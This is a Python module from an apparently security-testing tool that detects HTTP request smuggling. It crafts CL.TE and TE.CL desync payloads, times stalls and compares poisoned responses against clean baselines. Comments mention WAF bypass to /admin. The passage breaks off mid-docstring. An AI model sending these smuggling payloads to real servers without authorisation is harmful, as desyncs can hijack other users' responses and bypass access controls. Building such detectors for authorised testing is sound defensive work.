"""Detection oracle: turn a Probe + a target into a Finding.

Timing probes rely on a *stall*: one hop honours a framing header the other
ignored, so a parser blocks waiting for bytes that never arrive. To avoid
false positives from a merely slow server we (a) baseline with plain requests
and (b) send a well-formed chunked control; if the control also stalls the
signal is discarded.

Differential probes poison a sticky connection and compare the victim response
against a clean baseline victim.
"""
from __future__ import annotations

import statistics
import time

from .core import CRLF, Connection, Target, find_match, rec_mark, send_once
from .mutations import TE_MUTATIONS
from .results import Finding
from .techniques import BuildCtx, Probe, _raw

_TE_BY_KEY = {m.key: m for m in TE_MUTATIONS}
_ER_CACHE: dict[tuple, str] = {}
_BASE_CACHE: dict[tuple, tuple] = {}   # (clean, clean2, ctrl, stable) per target+path
# Per-target memo: does this front merely PIPELINE the smuggle (the victim still
# gets its OWN clean reply, sometimes late) rather than hide it (a real desync
# DISPLACES the victim)? Decided once with a patient read; see _pipelines_victim.
_PIPE_CACHE: dict[tuple, bool] = {}


class OracleConfig:
    def __init__(self, timeout: float = 5.0, hang_timeout: float = 8.0,
                 gap: float = 4.0, retries: int = 1, verify: bool = False):
        self.timeout = timeout
        self.hang_timeout = hang_timeout
        self.gap = gap
        self.retries = retries
        self.verify = verify


def _send_with_pause(conn: Connection, data: bytes,
                     pause_after: int | None, pause_secs: float) -> None:
    if pause_after is None or pause_after >= len(data) or pause_secs <= 0:
        conn.send(data)
        return
    conn.send(data[:pause_after])
    time.sleep(pause_secs)
    conn.send(data[pause_after:])


def measure_baseline(target: Target, ctx: BuildCtx, cfg: OracleConfig,
                     n: int = 3) -> float:
    req = _raw("GET", ctx.path, ctx.host, [], b"")
    samples = []
    for _ in range(n):
        try:
            r = send_once(target, req, timeout=cfg.timeout, verify=cfg.verify)
            samples.append(r.elapsed)
        except Exception:
            samples.append(cfg.timeout)
    return statistics.median(samples) if samples else cfg.timeout


_STICKY_CACHE: dict[tuple, bool] = {}
_STICKY_ERR: dict[tuple, str | None] = {}


def supports_sticky(target: Target, ctx: BuildCtx, cfg: OracleConfig) -> bool:
    """Does the target reuse a connection for a second request (keep-alive)?

    Differential confirmation is only meaningful when it does; otherwise the
    'victim' request lands on a fresh/closed socket and trivially looks poisoned.
    Memoized per host:port.
    """
    key = (target.host, target.port, target.tls)
    if key in _STICKY_CACHE:
        return _STICKY_CACHE[key]
    victim = _raw("GET", ctx.path, ctx.host, [], b"")
    ok = False
    err = None
    try:
        with Connection(target, timeout=cfg.timeout, verify=cfg.verify) as c:
            c.send(victim)
            r1 = c.read_response(timeout=cfg.timeout)
            c.send(victim)
            r2 = c.read_response(timeout=cfg.timeout)
            ok = (r1.status is not None and r2.status is not None
                  and not r2.closed and not r2.timed_out)
    except Exception as e:  # noqa: BLE001
        ok = False
        err = str(e)
    _STICKY_CACHE[key] = ok
    _STICKY_ERR[key] = err
    return ok


def _valid_chunked_control(ctx: BuildCtx) -> bytes:
    body = b"1" + CRLF + b"Z" + CRLF + b"0" + CRLF + CRLF
    return _raw(ctx.outer_method, ctx.path, ctx.host,
                [b"Transfer-Encoding: chunked"], body,
                extra_headers=ctx.outer_headers)


def _run_timing(target: Target, ctx: BuildCtx, probe: Probe,
                cfg: OracleConfig, baseline: float) -> Finding:
    rec_mark(f"PROBE {probe.cls} [{probe.mutation_key or 'plain'}] timing "
             f"name={probe.name!r}")
    elapsed_seen: list[float] = []
    err = None

    def attempt() -> bool | None:
        """Return True if stalled, False if not, None on error."""
        try:
            with Connection(target, timeout=cfg.hang_timeout, verify=cfg.verify) as c:
                _send_with_pause(c, probe.primary, probe.pause_after, probe.pause_secs)
                r = c.read_response(timeout=cfg.hang_timeout)
        except Exception as e:  # noqa: BLE001
            nonlocal err
            err = str(e)
            return None
        elapsed_seen.append(r.elapsed)
        return r.timed_out or r.elapsed >= baseline + cfg.gap

    # Fast path: one attempt. Only re-confirm when the first attempt stalls.
    first = attempt()
    if first is None and not elapsed_seen:
        return Finding(probe.name, probe.cls, "error", "n/a",
                       detail=f"transport error: {err}", probe=probe.name,
                       mutation_key=probe.mutation_key)

    attempts = 1
    hang_count = 1 if first else 0
    if first:
        for _ in range(max(0, cfg.retries)):
            attempts += 1
            if attempt():
                hang_count += 1

    if hang_count == 0:
        return Finding(probe.name, probe.cls, "safe", "n/a",
                       detail="no stall observed",
                       evidence={"baseline": round(baseline, 3),
                                 "elapsed": [round(x, 3) for x in elapsed_seen]},
                       probe=probe.name)

    # Guard: does a well-formed chunked request also stall? If so, discard.
    control_stalled = False
    try:
        cr = send_once(target, _valid_chunked_control(ctx),
                       timeout=cfg.hang_timeout, verify=cfg.verify)
        control_stalled = cr.timed_out or cr.elapsed >= baseline + cfg.gap
    except Exception:
        control_stalled = True

    if control_stalled:
        return Finding(probe.name, probe.cls, "info", "n/a",
                       detail="stall seen but valid-chunked control also stalled "
                              "(server slow / rejects chunked) -> inconclusive",
                       evidence={"baseline": round(baseline, 3),
                                 "elapsed": [round(x, 3) for x in elapsed_seen]},
                       probe=probe.name)

    confidence = "likely" if hang_count == attempts else "possible"
    # Timing is a *supplementary* signal: a stall only proves one hop honours TE,
    # not that two hops disagree (a lone TE-honouring backend stalls too). Never
    # a standalone 'vuln' - the differential pollution probe is what confirms.
    severity = "suspicious"
    return Finding(
        probe.name, probe.cls, severity, confidence,
        detail=f"stalled {hang_count}/{attempts} times vs baseline "
               f"{baseline:.2f}s - a hop honours TE ({probe.description}); "
               f"not proof of a two-hop desync, see the differential result",
        evidence={"baseline": round(baseline, 3),
                  "elapsed": [round(x, 3) for x in elapsed_seen],
                  "mutation": probe.mutation_key},
        probe=probe.name, mutation_key=probe.mutation_key,
    )


def _summ(r) -> dict:
    return {"status": r.status, "len": len(r.body),
            "timed_out": r.timed_out, "elapsed": round(r.elapsed, 3)}


def _pipelines_victim(target: Target, ctx: BuildCtx, cfg: OracleConfig,
                      poison: bytes, clean, base_wait: float) -> bool:
    """Does the front merely PIPELINE the smuggle (so the benign victim still
    receives its OWN clean reply, sometimes a little late) rather than hide it (a
    real hidden desync DISPLACES the victim - its own reply never appears)?

    Used only to disambiguate a strong same-connection FOREIGN/ctrl hit when the
    fast drain saw only two responses (the racy case): re-send poison + victim on a
    fresh socket and read PATIENTLY for a late clean victim. Memoised per target
    (and tried twice) because the late victim is timing-flaky; this is what tells a
    real desync (e.g. a naive CL-front) apart from an old proxy that honours TE and
    pipelines-then-serves (e.g. HAProxy) without a per-probe latency cost."""
    if clean is None or clean.status is None:
        return False
    key = (target.host, target.port, target.tls)
    if key in _PIPE_CACHE:
        return _PIPE_CACHE[key]
    victim = _raw("GET", ctx.path, ctx.host, [], b"")
    patient = min(cfg.hang_timeout, max(1.5, base_wait * 4))
    pipes = False
    for _ in range(3):   # the pipelining/mishandle signal is flaky; try a few times
        try:
            with Connection(target, timeout=cfg.hang_timeout, verify=cfg.verify) as c:
                c.send(poison)
                c.send(victim)
                for i in range(5):
                    r = c.read_response(timeout=(min(1.0, patient) if i == 0
                                                 else patient))
                    if r is None or r.status is None:
                        break
                    # a clean victim reply in a NON-carrier slot (i>=1) = the victim
                    # was served its own response -> the smuggle was pipelined.
                    if (i >= 1 and r.status == clean.status
                            and r.body == clean.body):
                        pipes = True
                        break
                    # a STICKY front that CLOSES the keep-alive connection mid-
                    # exchange (before cleanly delivering) is MISHANDLING the
                    # malformed framing (e.g. HAProxy parses + then drops the conn),
                    # not cleanly delivering a cross-user desync - a real same-conn
                    # desync front (e.g. a naive CL proxy) keeps the connection open.
                    if r.closed:
                        pipes = True
                        break
        except Exception:  # noqa: BLE001
            pass
        if pipes:
            break
    _PIPE_CACHE[key] = pipes
    return pipes


def _run_differential(target: Target, ctx: BuildCtx, probe: Probe,
                      cfg: OracleConfig, match: str | None = None,
                      capture: list | None = None) -> Finding:
    """The single, canonical desync confirmation used everywhere (test, smug,
    quick_detect). `match`: an extra success regex to hunt in the follow-up
    (for the smug/exploit path). `capture`: if a list, the confirming (or last)
    attempt's (label, request_bytes, response) tuples are appended for display."""
    rec_mark(f"PROBE {probe.cls} [{probe.mutation_key or 'plain'}] differential "
             f"name={probe.name!r}")

    def _done(f: Finding) -> Finding:
        """Annotate the wire log with this probe's verdict (no-op when not
        recording), then return the finding unchanged."""
        rec_mark(f"  -> {f.cls} {f.severity}/{f.confidence}: {f.detail[:240]}")
        return f

    victim = probe.victim if probe.victim is not None else _raw("GET", ctx.path, ctx.host, [], b"")

    # Connection-locked targets (no keep-alive, e.g. HTTP/2-only fronts) can STILL
    # be confirmed: we pipeline the poison + victim in one write so both reach the
    # back-end before any close. Only bail on a hard transport failure.
    sticky = supports_sticky(target, ctx, cfg)
    if not sticky:
        err = (_STICKY_ERR.get((target.host, target.port, target.tls)) or "")
        if any(s in err.lower() for s in ("refused", "timed out", "ssl",
                                          "certificate", "name or service",
                                          "unreachable", "reset")):
            return _done(Finding(
                probe.name, probe.cls, "error", "n/a",
                detail=f"connection failed: {err}",
                probe=probe.name, needs_sticky=True, mutation_key=probe.mutation_key))

    # Two clean baselines + the CONTROL: the direct response of the request we will
    # smuggle. We prefer the user's -x target (its page usually DIFFERS from the
    # homepage) over a random /{canary}, because a catch-all / SPA front serves the
    # SAME page for an unknown /{canary} - which would hide the desync (the victim
    # would receive the same bytes either way). Cached once per target+paths.
    bkey = (target.host, target.port, target.tls, ctx.path, ctx.smuggle_path,
            ctx.canary)
    if bkey not in _BASE_CACHE:
        try:
            clean = send_once(target, victim, timeout=cfg.timeout, verify=cfg.verify)
            clean2 = send_once(target, victim, timeout=cfg.timeout, verify=cfg.verify)
        except Exception as e:  # noqa: BLE001
            return _done(Finding(probe.name, probe.cls, "error", "n/a",
                                 detail=f"baseline victim failed: {e}",
                                 probe=probe.name))

        def _fetch(p):
            try:
                return send_once(target, _raw("GET", p, ctx.host, [], b""),
                                 timeout=cfg.timeout, verify=cfg.verify)
            except Exception:  # noqa: BLE001
                return None
        smug_path = ctx.smuggle_path or ("/" + ctx.canary)
        ctrl = _fetch(smug_path)
        # If the -x target is indistinguishable from the homepage (or failed), fall
        # back to /{canary}; keep whichever gives a control DISTINCT from clean.
        if ctrl is None or ctrl.body == clean.body:
            cc = _fetch("/" + ctx.canary)
            if cc is not None and cc.body != clean.body:
                smug_path, ctrl = "/" + ctx.canary, cc
        # The OUTER request's own benign response (e.g. POST / CL:0). The desync
        # often shifts the smuggled response into the CARRIER slot, so we judge the
        # carrier too - but the carrier is the OUTER method/path, which can legally
        # differ from GET / (405, a different page). Comparing the carrier against
        # THIS baseline (not the GET / one) avoids a POST-vs-GET false positive.
        try:
            outer_clean = send_once(target, _raw(ctx.outer_method, ctx.path, ctx.host,
                                                 [b"Content-Length: 0"], b""),
                                    timeout=cfg.timeout, verify=cfg.verify)
        except Exception:  # noqa: BLE001
            outer_clean = None
        stable = (clean.status == clean2.status and clean.body == clean2.body)
        _BASE_CACHE[bkey] = (clean, clean2, ctrl, stable, smug_path, outer_clean)
    clean, clean2, ctrl, baseline_stable, smug_path, outer_clean = _BASE_CACHE[bkey]

    canary = ctx.canary.encode()
    _te = _TE_BY_KEY.get(probe.mutation_key)
    # NOTE: the early-read is NOT used as a gate - it proved unreliable (it can
    # invert the direction, e.g. report CL.TE as "respond" on a front that is
    # genuinely CL.TE). Confirmation is the POSITIONAL test below, which is
    # direction-true on its own (only the correct framing delivers the smuggled
    # path's response) and free of pipelining false positives (a non-desyncing
    # front leaves the smuggled request inside the body -> victim stays clean).

    def _frame(sm: bytes, dangling: bool = False):
        """Wrap a smuggled payload `sm` in THIS probe's desync framing (so only
        the correct CL.TE/TE.CL direction actually smuggles it)."""
        if _te is None:
            return None
        if probe.cls == "TE.CL":
            inner = f"{len(sm):x}".encode() + CRLF + sm
            if not dangling:
                inner += CRLF + b"0" + CRLF + CRLF
            lines = [*_te.lines, f"Content-Length: {len(str(len(sm))) + 2}".encode()]
            return _raw(ctx.outer_method, ctx.path, ctx.host, lines, inner,
                        extra_headers=ctx.outer_headers)
        body = b"0" + CRLF + CRLF + sm                       # CL.TE
        lines = [f"Content-Length: {len(body)}".encode(), *_te.lines]
        return _raw(ctx.outer_method, ctx.path, ctx.host, lines, body,
                    extra_headers=ctx.outer_headers)

    # Smuggle GET {smug_path} (the control). TWO framings:
    #  - COMPLETE (self-terminating): the back-end serves it and QUEUES the
    #    response, so the victim receives it CLEANLY. This is what a real exploit
    #    uses - it delivers e.g. a WAF-bypassed 200 + /admin flag.
    #  - ABSORB (a Content-Length that eats the victim's request line): holds the
    #    smuggle open so a victim on a connection-locked front still completes it.
    sm_complete = f"GET {smug_path} HTTP/1.1\r\nHost: {ctx.shost}\r\n\r\n".encode()
    sm_absorb = (f"GET {smug_path} HTTP/1.1\r\nHost: {ctx.shost}\r\n"
                 f"Content-Length: 40\r\n\r\n").encode()
    poison_same = _frame(sm_complete) or probe.primary
    poison_cross = _frame(sm_absorb) or probe.primary
    # METHOD-PREFIX probe: a bare token with no line ending prepends to the
    # victim's method -> the back-end echoes it as an invalid method/request-line.
    token = ("Z" + ctx.canary).encode()
    poison_method = _frame(token, dangling=True)
    _choke = {400, 408, 411, 413, 414, 421, 431, 500, 501, 502, 503, 504}
    # Front-level rejection codes: if the smuggled path comes back as one of these
    # on the SAME connection, the front applied its OWN rule to the request (it was
    # NOT hidden) and no bypass occurred - the pipelining signature, not a desync.
    _block = {401, 403, 405, 407, 423, 451}

    def judge_pos(poisoned):
        """Did the victim receive some OTHER request's response in place of its own
        (a response-queue desync)? Positive, deterministic signals only."""
        if poisoned is None or poisoned.status is None:
            return None
        # (a) the victim received the CONTROL (the smuggled path's OWN direct
        # response): the control's distinctive body appears in the victim but not
        # in a clean one (`in raw` tolerates trailing pipelined bytes), or the
        # victim took the control's distinct status.
        if ctrl is not None and ctrl.status is not None and ctrl.body != clean.body:
            cbody = ctrl.body or b""
            if cbody and cbody in poisoned.raw and cbody not in clean.raw:
                return ("confirmed", "victim received the smuggled path's response",
                        "ctrl")
            if (poisoned.status == ctrl.status and clean.status is not None
                    and poisoned.status != clean.status):
                return ("confirmed", f"victim took the smuggled path's status "
                        f"({clean.status}->{poisoned.status})", "ctrl")
        # (b) a FOREIGN response: it differs from BOTH the GET / baseline AND the
        # OUTER request's own benign response (POST / etc.), and is not a server-
        # choke/garbage. It is then neither the victim's nor the carrier's expected
        # reply -> it is a response to a request we SMUGGLED (in whichever slot it
        # landed). Comparing against outer_clean too avoids a POST-vs-GET false
        # positive on the carrier. Essential for WAF-bypass, where the smuggled
        # 200 + /admin page differs from BOTH the homepage AND the blocked control.
        if (baseline_stable and clean.status is not None
                and poisoned.status not in _choke):
            diff_clean = (poisoned.status != clean.status
                          or poisoned.body != clean.body)
            diff_outer = (outer_clean is None or outer_clean.status is None
                          or poisoned.status != outer_clean.status
                          or poisoned.body != outer_clean.body)
            if diff_clean and diff_outer:
                return ("confirmed", "a FOREIGN response appeared on the socket "
                        "(differs from GET / and from the outer request's own "
                        "reply) - a smuggled request's response", "foreign")
        return None

    def judge_method(poisoned):
        """Positional: did the token corrupt the next request-line's method?"""
        if poisoned is None or poisoned.status is None:
            return None
        if poisoned.status in (400, 405, 501) and token in poisoned.raw \
                and token not in clean.raw:
            return ("confirmed", "smuggled prefix corrupted the next request-line "
                    "(server echoed the token as an invalid method)", "method")
        return None

    def ev_for(poisoned, how):
        return {"method": how, "clean_victim": _summ(clean),
                "poisoned_victim": _summ(poisoned) if poisoned else None,
                "canary_ctrl": _summ(ctrl) if ctrl else None,
                "baseline_stable": baseline_stable, "mutation": probe.mutation_key}

    last_err = None
    seen = False
    pipelined = False   # the front parsed the smuggle as a separate request (not hidden)
    # Size the read windows to the target's OWN response time (clean.elapsed), not
    # a fixed cap: a desync response arrives about as fast as a normal one, so a
    # few x RTT confirms a hit while a MISS still fails quickly. (A fixed 0.8s cap
    # silently missed real desyncs on any target slower than that.) The 5xRTT term
    # scales to a DISTANT lab unchanged; only the floor is low, so a fast (localhost/
    # LAN) target is not made to wait ~1s per empty drain slot - that floor was the
    # dominant cost of the full sweep. For any target slower than ~80ms RTT the
    # 5xRTT term dominates and this is identical to before.
    rtt = max(0.02, getattr(clean, "elapsed", 0.2) or 0.2)
    wait = min(cfg.hang_timeout, max(0.4, 5 * rtt))
    carrier_wait = min(cfg.hang_timeout, max(0.25, 2 * rtt))

    def _drain(c, n=3):
        """Read up to n responses (the smuggled reply may land in the carrier slot
        OR the victim slot - judge all of them). Each read uses the full RTT-sized
        window so a slow (distant) lab's response is not missed; it stops at the
        first slot with no response.

        NOTE: deliberately NOT made 'patient across empty slots' like the sticky-
        canary drain (_drain_until). Here the signal is POSITIONAL, not a specific
        canary: on a racy/mishandling front (e.g. HAProxy) a late-arriving response
        is ambiguous (pipelining vs desync), and waiting for it tips the flaky
        SUSP<->DESN calibration toward a false DESN. The positional path already has
        its own retries + the _pipelines_victim disambiguator; patience belongs only
        where we wait for a KNOWN token (the CVE/canary path)."""
        out = []
        for i in range(n):
            try:
                r = c.read_response(timeout=(carrier_wait if i == 0 else wait))
            except Exception:  # noqa: BLE001
                break
            out.append(r)
            if r is None or r.status is None:
                break
        return out

    def _cross(poison):   # poison on conn A, benign victim on a FRESH conn B
        with Connection(target, timeout=cfg.hang_timeout, verify=cfg.verify) as c:
            c.send(poison)
            try:
                c.read_response(timeout=min(1.0, cfg.hang_timeout))
            except Exception:  # noqa: BLE001
                pass
        return [send_once(target, victim, timeout=wait, verify=cfg.verify)]

    def _same(poison):    # poison + victim pipelined on ONE connection
        # Drain EVERY response: a desync can shift the smuggled response into the
        # carrier slot (first read), so we must judge all of them, not just the
        # victim slot. (That carrier-slot case silently read SAFE before.)
        with Connection(target, timeout=cfg.hang_timeout, verify=cfg.verify) as c:
            c.send(poison)
            c.send(victim)
            return _drain(c, 3)

    # SAME-connection confirms on any keep-alive (sticky) front and is fast (one
    # pipelined write), so it is the primary test. CROSS-connection is only needed
    # for CONNECTION-LOCKED fronts (no keep-alive) where same-connection can't
    # observe the follow-up - running it per-mutation on a sticky target just made
    # the sweep slow. Positional confirmation only - no timing, no early-read gate.
    phases = [("same-connection", _same, poison_same)]
    if not sticky:
        phases.append(("cross-connection", _cross, poison_cross))
    for how, runner, poison_pos in phases:
        # method-prefix is a fallback for catch-all fronts; run it once per
        # direction (on te.plain) rather than for every obfuscation, to keep the
        # sweep fast - positional is the primary signal.
        method_tries = 1 if probe.mutation_key in (None, "te.plain") else 0
        # Retry the positional test: whether the smuggled request lands on the
        # back-end connection the victim then reuses is timing-dependent, so a
        # single try can miss a real desync (false SAFE). A few independent tries
        # (each a fresh connection) make confirmation reliable.
        for poison, judge, lbl, tries in (
                (poison_pos, judge_pos, "positional", 3),
                (poison_method, judge_method, "method-prefix", method_tries)):
            if poison is None:
                continue
            for _ in range(tries):
                try:
                    pvs = runner(poison)   # a LIST of drained responses
                except Exception as e:  # noqa: BLE001
                    last_err = str(e)
                    continue
                if not pvs:
                    continue
                seen = True
                # Judge EVERY drained response and CATEGORISE each hit - the smuggled
                # reply may land in the carrier slot, the victim slot, or (on a
                # connection-locked front) be the only reply. Priorities:
                #   match  : a --match hit anywhere = REAL content delivered (strongest)
                #   strong : branch(a) ctrl-match / branch(b) FOREIGN in a non-carrier
                #            slot / method-prefix corruption = a genuine smuggled reply
                #   weak   : a front-level BLOCK (403/...) on same-conn, or branch(b)
                #            FOREIGN on the slot-0 CARRIER when later slots exist (the
                #            outer request's OWN reply, which varies by body) =
                #            pipelining / carrier noise, NOT a hidden desync
                match_hit = None       # (pv, m)
                strong = None          # (pv, why)
                saw_weak = False

                def _later(i):
                    return any(p is not None and p.status is not None
                               for p in pvs[i + 1:])

                for idx, pv in enumerate(pvs):
                    if pv is None or pv.status is None:
                        continue
                    m = find_match(pv.raw, match) if match else None
                    if m is not None and match_hit is None:
                        match_hit = (pv, m)
                    j = judge(pv)
                    if not j:
                        continue
                    _conf, _why, _kind = j
                    # a front-level BLOCK on the same connection = the front applied
                    # its OWN rule to the (parsed, pipelined) request: no bypass.
                    # (method-prefix corruption legitimately yields 400/405 - exempt.)
                    if (how == "same-connection" and pv.status in _block
                            and _kind != "method"):
                        saw_weak = True
                        continue
                    # slot-0 FOREIGN that is just the outer request's OWN carrier
                    # reply: same status as the benign outer request AND later slots
                    # exist (the connection stayed alive, so slot 0 is the carrier,
                    # not a connection-locked single smuggled reply). SKIP it as noise
                    # - it is neither evidence of a desync nor of pipelining (the
                    # carrier legitimately differs from POST / CL:0 by body length).
                    if (_kind == "foreign" and idx == 0 and outer_clean is not None
                            and outer_clean.status is not None
                            and pv.status == outer_clean.status and _later(0)):
                        continue
                    if strong is None:
                        strong = (pv, _why)

                # RESPONSE-COUNT guard (same-connection, no --match): we sent exactly
                # TWO client requests (poison + victim). A genuine same-connection
                # desync returns at most two responses (the carrier, and the victim
                # slot which the smuggle displaces). If the front returns a THIRD
                # status-bearing response, it PARSED the smuggled request(s) as
                # separate pipelined requests - the smuggle was not hidden from the
                # front, so it is pipelining, not a cross-user desync. (A --match hit
                # = real content delivered, so it still wins.)
                nresp = sum(1 for p in pvs if p is not None and p.status is not None)
                if (how == "same-connection" and match_hit is None and nresp >= 3):
                    strong = None
                    saw_weak = True

                # If a strong hit survived with only TWO responses (the fast drain
                # may have MISSED a late third = the victim's own reply), do one
                # memoised patient check: a front that pipelines serves the victim
                # clean (late) -> downgrade to pipelining/weak; a real hidden desync
                # displaces the victim (no clean reply) -> keep the confirmation.
                if (strong is not None and match_hit is None
                        and how == "same-connection" and sticky and nresp < 3
                        and _pipelines_victim(target, ctx, cfg, poison, clean, wait)):
                    strong = None
                    saw_weak = True

                if match_hit is None and strong is None:
                    if saw_weak:
                        pipelined = True
                        break   # this probe only pipelines/carrier-noises; stop
                    continue    # nothing this attempt; retry
                if match_hit is not None:    # prefer proven delivery
                    pv, m = match_hit
                    conf, why = "confirmed", f"--match hit in the smuggled response: {m}"
                else:
                    pv, why = strong
                    m, conf = None, "confirmed"
                if capture is not None:   # show the confirming exchange
                    capture[:] = [("smuggle (poison)", poison, None),
                                  (f"smuggled response ({smug_path})", victim, pv)]
                cross = how == "cross-connection"
                return _done(Finding(
                    probe.name, probe.cls, "vuln", conf,
                    detail=(f"{how.upper()} {probe.cls} desync - {why} ({lbl})."
                            + (" A request on a SEPARATE connection was polluted - "
                               "affects other users." if cross else "")),
                    evidence=dict(ev_for(pv, f"{how}/{lbl}"), match=m),
                    probe=probe.name, needs_sticky=not cross,
                    mutation_key=probe.mutation_key,
                    exploited=bool(m)))   # [VULN] only when --match proved impact

    if last_err and not seen:
        return _done(Finding(probe.name, probe.cls, "error", "n/a",
                             detail=f"send failed: {last_err}", probe=probe.name))
    if pipelined:
        return _done(Finding(
            probe.name, probe.cls, "suspicious", "possible",
            detail="the smuggled request was PIPELINED, not hidden: the front "
                   "parsed it as a separate request and the victim still received "
                   "its OWN response (a blocked/own-page reply means the front's "
                   "rules still applied). Not a confirmed cross-user desync - verify "
                   "by hand, or pass --match if real content was actually delivered",
            evidence={"victim": _summ(clean), "control": _summ(ctrl),
                      "mutation": probe.mutation_key},
            probe=probe.name, mutation_key=probe.mutation_key))
    return _done(Finding(probe.name, probe.cls, "safe", "n/a",
                         detail="no positional pollution: the victim never received "
                                "the smuggled path's response (same- or "
                                "cross-connection)",
                         evidence={"victim": _summ(clean), "control": _summ(ctrl)},
                         probe=probe.name, mutation_key=probe.mutation_key))


def early_read(target: Target, ctx: BuildCtx, cfg: OracleConfig,
               direction: str, te) -> str:
    """Kettle's early-read front-end classifier for ONE TE obfuscation.

    Returns "hang" (a real desync: the front-end buffers, disagreeing with a
    chunked back-end), "respond" (the front-end parsed it the normal way - just
    pipelining, not a desync), "closed", or "error".

    CL.TE: send a valid empty chunked body but a larger Content-Length. If the
    front honours TE it sees the 0-chunk and responds; if it ignores the
    obfuscated TE and uses CL it waits for the missing bytes -> hang.
    TE.CL: send an *incomplete* chunked body sized to satisfy CL. If the front
    honours TE it waits for the chunk terminator -> hang; if it uses CL it has
    enough bytes and responds.
    """
    if direction == "CL.TE":
        body = b"0" + CRLF + CRLF
        raw_lines = [f"Content-Length: {len(body) + 24}".encode(), *te.lines]
    else:  # TE.CL
        body = b"1" + CRLF + b"Z"  # declared chunk, no terminating 0-chunk
        raw_lines = [*te.lines, f"Content-Length: {len(body)}".encode()]
    req = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, body,
               extra_headers=ctx.outer_headers)
    try:
        with Connection(target, timeout=cfg.hang_timeout, verify=cfg.verify) as c:
            c.send(req)
            # Short window: a normal response arrives fast; no response == hang.
            r = c.read_response(timeout=min(2.0, cfg.hang_timeout))
    except Exception:  # noqa: BLE001
        return "error"
    if r.status is not None:
        return "respond"
    if r.timed_out:
        return "hang"
    return "closed"


def _run_info(target: Target, ctx: BuildCtx, probe: Probe,
              cfg: OracleConfig) -> Finding:
    rec_mark(f"PROBE {probe.cls} info name={probe.name!r}")
    try:
        with Connection(target, timeout=cfg.timeout, verify=cfg.verify) as c:
            c.send(probe.primary)
            r1 = c.read_response(timeout=cfg.timeout)
            r2 = None
            if probe.victim is not None:
                c.send(probe.victim)
                r2 = c.read_response(timeout=cfg.timeout)
    except Exception as e:  # noqa: BLE001
        return Finding(probe.name, probe.cls, "error", "n/a",
                       detail=f"error: {e}", probe=probe.name)
    ev = {"request1": _summ(r1)}
    if r2 is not None:
        ev["request2"] = _summ(r2)
    return Finding(probe.name, probe.cls, "info", "n/a",
                   detail=probe.description + " (review responses manually)",
                   evidence=ev, probe=probe.name, needs_sticky=probe.needs_sticky)


def run_probe(target: Target, ctx: BuildCtx, probe: Probe,
              cfg: OracleConfig, baseline: float, match: str | None = None) -> Finding:
    if probe.kind == "timing":
        return _run_timing(target, ctx, probe, cfg, baseline)
    if probe.kind == "differential":
        return _run_differential(target, ctx, probe, cfg, match=match)
    return _run_info(target, ctx, probe, cfg)


def _drain(conn: Connection, n: int, timeout: float) -> list:
    outs = []
    for _ in range(n):
        try:
            r = conn.read_response(timeout=timeout)
        except Exception:  # noqa: BLE001
            break
        outs.append(r)
        if r.status is None or r.closed:
            break
    return outs


def _drain_until(conn: Connection, n: int, per_read: float, total: float,
                 stop_pred=None) -> list:
    """Drain up to `n` responses, PATIENTLY, for a possibly-desynced stream.

    Lesson learned from latent / remote targets (not just the fast local lab): a
    desync that HOLDS the connection delivers the smuggled or leaked response LATE
    - often after an immediate, unrelated reply and a quiet gap. A naive drain that
    bails at the first empty slot therefore MISSES the delivery and mislabels a real
    desync as a 'suspicious stall' that never progresses. We instead keep reading
    across quiet gaps until one of: `stop_pred(outs)` is satisfied (e.g. the canary
    arrived - we stop AT ONCE, so a fast target is exactly as quick as before); the
    peer closes; `n` slots are read; or the total time budget (<= hang_timeout) is
    spent. Each read waits `per_read`, clamped to the remaining budget. A fast
    target that answers immediately never spends the budget, so this adds latency
    ONLY when something is genuinely being held - which is exactly when we must
    wait. Nothing about detection logic changes - only how long we are willing to
    listen before concluding."""
    import time as _t
    outs: list = []
    got = 0  # count only STATUS-bearing responses toward `n`; empty slots are just
    #          waiting for a late delivery and must not exhaust the budget early.
    deadline = _t.monotonic() + max(0.0, total)
    while got < max(1, n):
        remaining = deadline - _t.monotonic()
        if remaining <= 0:
            break
        try:
            r = conn.read_response(timeout=min(per_read, remaining))
        except Exception:  # noqa: BLE001
            break
        outs.append(r)
        if stop_pred is not None and stop_pred(outs):
            break
        if r.closed:
            break
        if r.status is not None:
            got += 1
    return outs


def run_sticky_canary(target: Target, ctx: BuildCtx, primary: bytes,
                      cfg: OracleConfig, *, title: str, cls: str = "CVE",
                      send_victim: bool = True, reads: int = 3,
                      control_primary: bytes | None = None) -> Finding:
    """Send `primary` on a sticky socket, drain several responses, and look for
    the canary anywhere in them. Needed when the smuggled request produces its
    own response (e.g. Gunicorn Sec-WebSocket-Key1) so a single victim read
    would misalign with the response stream.

    `control_primary`: a payload WITHOUT this CVE's specific trigger (e.g. the
    same smuggle minus the Sec-WebSocket-Key1 header). If the canary reflects with
    BOTH the primary and the control, the reflection is a GENERIC desync of the
    target, NOT this CVE's mechanism -> not attributed (avoids crediting a
    gunicorn-specific bug to any CL.TE-desyncing two-hop stack).
    """
    rec_mark(f"CVE {title} ({cls})")
    if not supports_sticky(target, ctx, cfg):
        return Finding(title, cls, "info", "n/a",
                       detail="target does not reuse connections - N/A",
                       needs_sticky=True)
    canary = ctx.canary.encode()
    victim = _raw("GET", ctx.path, ctx.host, [], b"")
    # Baseline so a canary that happens to appear in a normal response (banner,
    # body, ...) can't produce a false confirmation. Time it for an adaptive drain
    # window: a reflected canary arrives about as fast as a normal reply, so a few
    # x RTT confirms a hit while a MISS fails fast - no fixed multi-second-per-read
    # wait (which made this probe the slow part of the sweep). The 5xRTT term still
    # scales to a distant lab; only the floor is low.
    rtt = 0.2
    try:
        _c = send_once(target, victim, timeout=cfg.timeout, verify=cfg.verify)
        clean_raw = _c.raw
        rtt = max(0.02, _c.elapsed or 0.2)
    except Exception:  # noqa: BLE001
        clean_raw = b""
    drain_to = min(cfg.hang_timeout, max(0.5, 5 * rtt))
    # Patience budget for a HELD delivery: a desync back-end often serves the
    # smuggled reply a round-trip or two after the victim completes it. Scales to a
    # distant target (10xRTT) and is capped at --hang-timeout; a fast target never
    # spends it (we stop the instant the canary arrives). This is what turns the
    # remote 'suspicious stall' into a confirmed reflection without slowing the
    # local lab (where the canary is already there on the first read).
    patient = min(cfg.hang_timeout, max(3.0, 0.5 * cfg.hang_timeout, 12 * rtt))
    attempts = 1 + max(0, cfg.retries)

    def _reflects(prim):
        """Run the sticky attempts for `prim`; return (reflected, statuses, stalled).
        Send primary, pause so the back-end settles into waiting for the dangling
        request, send the victim that completes it, then drain the whole stream -
